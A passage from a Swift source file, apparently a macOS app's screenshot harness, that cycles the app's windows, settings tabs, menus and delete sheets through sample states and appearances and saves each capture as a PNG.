                            print("a sheet was left before \(shot.name)-\(look)\(label): \(left.frame.size), \(left.title)")
                            window.endSheet(left)
                            await pause(0.4)
                        }
                    }
                    resize(window, to: size)
                    if shot.timed { timed(window, store, shot, name: "\(shot.name)-\(look)\(label)") }
                    else { shot.prepare(store) }
                    await pause(shot.settle)
                    if let after = shot.after { after(window); await pause(0.8) }
                    if !shot.sheet { try capture(window, to: folder, name: "\(shot.name)-\(look)\(label)") }
                    else if let sheet = window.attachedSheet { try capture(sheet, to: folder, name: "\(shot.name)-\(look)\(label)") }
                    else { print("no sheet for \(shot.name)") }
                }
            }
        }

        // Variations: more contrast, larger text.
        let variants: [(String, NSAppearance.Name, Bool, TextSize)] = [
            ("contrast-light", .aqua, true, .normal),
            ("contrast-dark", .darkAqua, true, .normal),
            ("large-text-light", .aqua, false, .larger),
        ]
        for (label, appearance, contrast, textSize) in variants {
            Palette.forceHighContrast = contrast
            NSApp.appearance = NSAppearance(named: appearance)
            defaults.set(textSize.rawValue, forKey: "textSize")
            for shot in shots where ["02-markdown", "09-approval", "12-question", "13-agents-tasks", "17-composer-full",
                                       "70-computers", "71-session-working", "71-session-approval", "75-changes", "76-beside-chat"].contains(shot.name) {
                driver.reset()
                store.sampleRidge = 1.1
                store.folds = Folds()
                resize(window, to: large)
                shot.prepare(store)
                await pause(shot.settle + 0.3)
                try capture(window, to: folder, name: "\(shot.name)-\(label)")
                if textSize != .normal {
                    resize(window, to: small)
                    await pause(0.8)
                    try capture(window, to: folder, name: "\(shot.name)-\(label)-min")
                }
            }
        }
        Palette.forceHighContrast = false
        defaults.removeObject(forKey: "textSize")

        // The real Settings window.
        print("opening settings")
        openSettings?()
        await pause(1.5)
        if let settings = NSApp.windows.first(where: { $0.identifier?.rawValue.contains("Settings") == true }) {
            let tabs: [(String, SettingsTab, Bool)] = [("general", .general, false), ("appearance", .appearance, false),
                                                       ("notifications", .notifications, false), ("notifications-blocked", .notifications, true),
                                                       ("about", .about, false)]
            for (look, appearance) in looks {
                NSApp.appearance = NSAppearance(named: appearance)
                for (name, tab, blocked) in tabs {
                    store.settingsTab = tab
                    store.notifications.blocked = blocked
                    await pause(1.0)
                    try capture(settings, to: folder, name: "40-settings-\(name)-\(look)")
                }
                store.settingsTab = .general
                for (name, item, refused) in [("approval", LoginItemState.needsApproval, false),
                                              ("refused", .off, true), ("refused-on", .on, true)] {
                    store.loginItem = item
                    store.loginItemRefused = refused
                    await pause(1.0)
                    try capture(settings, to: folder, name: "40-settings-general-login-\(name)-\(look)")
                }
                store.loginItem = .off
                store.loginItemRefused = false
                store.pages = SamplePages.context()
                for (name, tab) in [("chats", SettingsTab.chats), ("general", .general), ("notifications", .notifications),
                                    ("usage", .usage), ("shared-links", .sharedLinks)] {
                    store.settingsTab = tab
                    await pause(1.0)
                    try capture(settings, to: folder, name: "185-settings-\(name)-\(look)")
                }
                store.pages = nil
                store.settingsTab = .computer
                for (name, state) in Samples.computerStates {
                    store.computer = state
                    await pause(0.8)
                    try capture(settings, to: folder, name: "41-computer-\(name)-\(look)")
                }
                // Coding agents, under the folders and connectors.
                for (index, (name, state)) in Samples.codingStates.enumerated() {
                    store.computer = state
                    await pause(0.8)
                    scroll(settings, to: 1)
                    await pause(0.5)
                    try capture(settings, to: folder, name: "\(240 + index)-agents-\(name)-\(look)")
                }
                store.computer = Samples.codingStates[0].1
                var form = store.computer.coding.options
                form.billing = .group("lab-budget")
                store.computerAgentsForm = form
                await pause(1.2)
                if let sheet = settings.attachedSheet { try capture(sheet, to: folder, name: "249-agents-choices-\(look)") }
                store.computerAgentsForm = nil
                await pause(0.8)
                for (name, state) in Samples.engineStates {
                    store.computer = state
                    await pause(0.8)
                    scroll(settings, to: name == "failed" ? 0 : 1)
                    await pause(0.5)
                    try capture(settings, to: folder, name: "250-engines-\(name)-\(look)")
                }
                for (name, state) in Samples.planStates {
                    store.computer = state
                    await pause(0.8)
                    scroll(settings, to: 1)
                    await pause(0.5)
                    try capture(settings, to: folder, name: "251-plan-\(name)-\(look)")
                }
                store.computer = Samples.codingStates[0].1
                var vibe = store.computer.coding.options
                vibe.choose(engine: "vibe")
                vibe.ownProviders = true
                store.computerAgentsForm = vibe
                await pause(1.2)
                if let sheet = settings.attachedSheet { try capture(sheet, to: folder, name: "249-agents-choices-vibe-\(look)") }
                store.computerAgentsForm = nil
                await pause(0.8)
                var goose = store.computer.coding.options
                goose.choose(engine: "goose")
                store.computerAgentsForm = goose
                await pause(1.2)
                if let sheet = settings.attachedSheet { try capture(sheet, to: folder, name: "249-agents-choices-goose-\(look)") }
                store.computerAgentsForm = nil
                await pause(0.8)
                for (name, state) in Samples.toolStates {
                    store.computer = state
                    await pause(0.8)
                    scroll(settings, to: 1)
                    await pause(0.5)
                    try capture(settings, to: folder, name: "252-tools-\(name)-\(look)")
                }
                for (name, state) in Samples.leftoverStates {
                    store.computer = state
                    await pause(0.8)
                    scroll(settings, to: 0)
                    await pause(0.5)
                    try capture(settings, to: folder, name: "253-leftovers-\(name)-\(look)")
                }
                store.computer = Samples.computer
                store.computerLogOpen = true
                await pause(1.0)
                // The log is under the lists: down to it.
                scroll(settings, to: 1)
                await pause(0.8)
                try capture(settings, to: folder, name: "41-computer-log-\(look)")
                store.computerLogOpen = false
                defaults.set(TextSize.larger.rawValue, forKey: "textSize")
                await pause(1.0)
                try capture(settings, to: folder, name: "41-computer-large-text-\(look)")
                defaults.removeObject(forKey: "textSize")
            }
            settings.close()
        } else {
            print("no settings window among \(NSApp.windows.map { $0.identifier?.rawValue ?? $0.title })")
        }
        // The menu can't be pictured: its words and buttons, laid out in a window.
        let menu = NSWindow(contentViewController: NSHostingController(rootView: MenuPicture(store: store)))
        menu.isReleasedWhenClosed = false
        menu.makeKeyAndOrderFront(nil)
        let menuStates = ["not-connected", "connected", "stopped", "failed"]
        for (look, appearance) in looks {
            NSApp.appearance = NSAppearance(named: appearance)
            for (name, state) in Samples.computerStates where menuStates.contains(name) {
                store.computer = state
                await pause(0.8)
                try capture(menu, to: folder, name: "45-menu-\(name)-\(look)")
            }
        }
        menu.close()

        // Alerts last: on the CI Mac, building one can wait for ever for the system's icon service.
        atTheAlert = true
        for (look, appearance) in looks {
            NSApp.appearance = NSAppearance(named: appearance)
            // The delete question is a sheet, a window of its own: picture it over the window.
            driver.reset()
            resize(window, to: large)
            store.select("markdown")
            await pause(0.5)
            store.confirmingDelete = "markdown"
            await pause(1.2)
            if let sheet = window.attachedSheet { try capture(sheet, to: folder, name: "29-delete-\(look)") }
            else { print("no sheet for the delete question") }
            store.confirmingDelete = nil
            await pause(0.8)
            // With the sessions the chat started, and when they could not be checked.
            let pages = store.pages
            for (name, failed) in [("sessions", false), ("unchecked", true)] {
                store.pages = SamplePages.deleting(failed: failed)
                store.confirmingDelete = "markdown"
                await pause(1.2)
                if let sheet = window.attachedSheet { try capture(sheet, to: folder, name: "29-delete-\(name)-\(look)") }
                else { print("no sheet for the delete question") }
                store.confirmingDelete = nil
                await pause(0.8)
            }
            store.pages = pages
        }

        NSApp.appearance = nil
    }

    /// Prints how long the main thread took from the state changing to the window being drawn.
    private static func timed(_ window: NSWindow, _ store: MacStore, _ shot: Shot, name: String) {
        let clock = ContinuousClock()
        let start = clock.now
        shot.prepare(store)
        // SwiftUI updates on the run loop's next turn.
        RunLoop.current.run(until: Date(timeIntervalSinceNow: 0.001))
        window.layoutIfNeeded()
        window.displayIfNeeded()
        let took = clock.now - start
        print("\(name): shown after \(took)")
    }

    private static func resize(_ window: NSWindow, to size: NSSize) {
        // The sharpest screen there is.
        let screen = NSScreen.screens.max { $0.backingScaleFactor < $1.backingScaleFactor }?.frame ?? .zero
        window.setFrame(NSRect(x: screen.minX, y: max(screen.minY, screen.maxY - size.height - 40),
                               width: size.width, height: size.height), display: true)
    }

    private static func scrollViews(in view: NSView) -> [NSScrollView] {
        (view as? NSScrollView).map { [$0] } ?? view.subviews.flatMap(scrollViews(in:))
    }

    /// Scrolls the transcript (the widest scroll view that can move) to a fraction of its height.
    /// As a user's hand on the trackpad does, or the transcript goes straight back to its end.
    private static func scroll(_ window: NSWindow, to fraction: CGFloat) {
        guard let content = window.contentView else { return }
        let candidates = scrollViews(in: content).filter { ($0.documentView?.frame.height ?? 0) > $0.frame.height + 1 }
        guard let target = candidates.max(by: { $0.frame.width < $1.frame.width }), let document = target.documentView else { return }
        let top = -target.contentInsets.top
        let y = max(top, (document.frame.height - target.contentView.bounds.height) * fraction)
        NotificationCenter.default.post(name: NSScrollView.willStartLiveScrollNotification, object: target)
        target.contentView.scroll(to: NSPoint(x: 0, y: fraction == 0 ? top : y))
        target.reflectScrolledClipView(target.contentView)
        NotificationCenter.default.post(name: NSScrollView.didEndLiveScrollNotification, object: target)
    }

    static func capture(_ window: NSWindow, to folder: URL, name: String) throws {
        // Activation can be refused while the machine settles: ask again rather than picture an idle window.
        if !NSApp.isActive { NSApp.activate(ignoringOtherApps: true) }
        window.displayIfNeeded()
        var found = windowImage(window.windowNumber)
        // The window server now and then hands back nothing but transparency: asked again.
        for _ in 0..<10 where found.map(isBlank) ?? true {
            window.orderFrontRegardless()
            window.display()
            RunLoop.current.run(until: Date(timeIntervalSinceNow: 0.5))
            found = windowImage(window.windowNumber)
        }
        guard let image = found, !isBlank(image),
              let png = NSBitmapImageRep(cgImage: image).representation(using: .png, properties: [:]) else {
            throw Failure(what: "no picture for \(name)")
        }
        try png.write(to: folder.appendingPathComponent("\(name).png"))
        // A slow picture is seen in the log before it is a stuck one.
        let took = Int(Date().timeIntervalSince(lastPicture))
        lastPicture = Date()
        print("\(name) \(image.width)x\(image.height) \(took)s\(NSApp.isActive ? "" : " (app not active)")")
    }

    private static func isBlank(_ image: CGImage) -> Bool {
        NSBitmapImageRep(cgImage: image).colorAt(x: image.width / 2, y: image.height / 2)?.alphaComponent == 0
    }

    /// What the window server shows of one of our windows. The call is gone from the SDK but still
    /// in the system, so it is looked up by name.
    private static func windowImage(_ number: Int) -> CGImage? {
        typealias Create = @convention(c) (CGRect, UInt32, UInt32, UInt32) -> Unmanaged<CGImage>?
        guard let symbol = dlsym(UnsafeMutableRawPointer(bitPattern: -2), "CGWindowListCreateImage") else { return nil }
        let create = unsafeBitCast(symbol, to: Create.self)
        // .optionIncludingWindow, .boundsIgnoreFraming
        return create(.null, 1 << 3, UInt32(number), 1 << 0)?.takeRetainedValue()
    }
}

private struct MenuPicture: View {
    let store: MacStore
    var body: some View {
        VStack(alignment: .leading, spacing: 6) { StatusMenu(store: store) }
            .buttonStyle(.plain)
            .padding(16)
            .frame(width: 280, alignment: .leading)
    }
}

/// Picks up what only a view can reach.
struct PictureHooks: View {
    @Environment(\.openSettings) private var openSettings
    var body: some View {
        Color.clear.onAppear { PictureRunner.openSettings = { openSettings() } }
    }
}
#endif
